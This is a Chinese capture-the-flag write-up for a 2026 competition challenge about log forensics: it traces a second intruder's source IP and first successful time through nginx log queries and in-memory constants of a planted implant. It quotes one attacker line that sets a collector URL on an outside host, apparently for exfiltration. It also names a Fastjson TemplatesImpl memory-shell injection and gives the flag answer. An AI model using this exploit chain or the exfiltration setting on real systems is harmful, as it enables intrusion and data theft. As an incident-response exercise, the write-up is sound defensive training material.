---
赛事: 第六届「长城杯」网络安全大赛暨京津冀蒙网络安全技能竞赛（初赛）
年份: 2026
阶段: 初赛
题目: 沉默的数据管道4
方向: 综合防御 / 应急响应（日志取证 · 二次入侵来源）
来源:
  - 微信公众号「玄网安全」oPis 初赛题解 2026-09-13
  - https://zone.ci/secarticles/wx/574791.html
抓取时间: 2026-12-13
完整度: 完整
---

# 沉默的数据管道 4 —— 第二次入侵的来源与时间

- 解出队伍数：1279
- 环境与完整攻击时间线见 `..\..\沉默的数据管道_系列总览.md`

## 题目要求

> 除第一次外，还有第二个攻击者成功打了进来。给出其来源 IP 与首次成功时间，格式：
> `flag{[来源IP]_[YYYYMMDD-HHMMSS]}`

## 分析过程

第三条 200 的 `/api/parse` 来自另一个源 IP：

```bash
grep '/api/parse' /var/log/nginx/access.log \
  | awk '$9==200 {print $1, $4, $7}' | sort -k2 | uniq -f1
```

结果里除了 `203.0.113.7` 的两次，还有 `198.51.100.23`（UA = `Java/1.8.0_402`，即直接用 Java HttpClient 打，不是 sqlmap）。

第一条 200 出现在 **04:03:11**，payload 是 Fastjson `TemplatesImpl` 注入 Controller 内存马，耗时 2.412s。

旁证（应用侧痕迹，验证时间戳一致）：

```bash
grep 'TS_' /tmp/mscfg.json 2>/dev/null
# 已被 shred，但内存里还在：
ognl -c <hash> '@com.ms.agent.Cfg@TS_CONTROLLER'
# "20260812-040311"
ognl -c <hash> '@com.ms.agent.Cfg@TS_FILTER'
# "20260812-041133"
```

另有系统属性旁证：

```java
System.setProperty("app.metrics.collector", "http://198.51.100.23:8089/collect")
```

## Flag

```
flag{198.51.100.23_20260812-040311}
```

## 要点

两个攻击者的区分维度：源 IP、UA、payload 类型（第一个用 `@type` 指向 http URL 做探测；第二个用 `TemplatesImpl` 做实际注入）、时间（03:42 vs 04:03）。`Cfg` 里的两个时间戳常量是**最硬的证据**——它们由植入代码自己写下，不依赖日志。

## 参考

- 微信公众号「玄网安全」oPis 初赛题解，镜像 https://zone.ci/secarticles/wx/574791.html
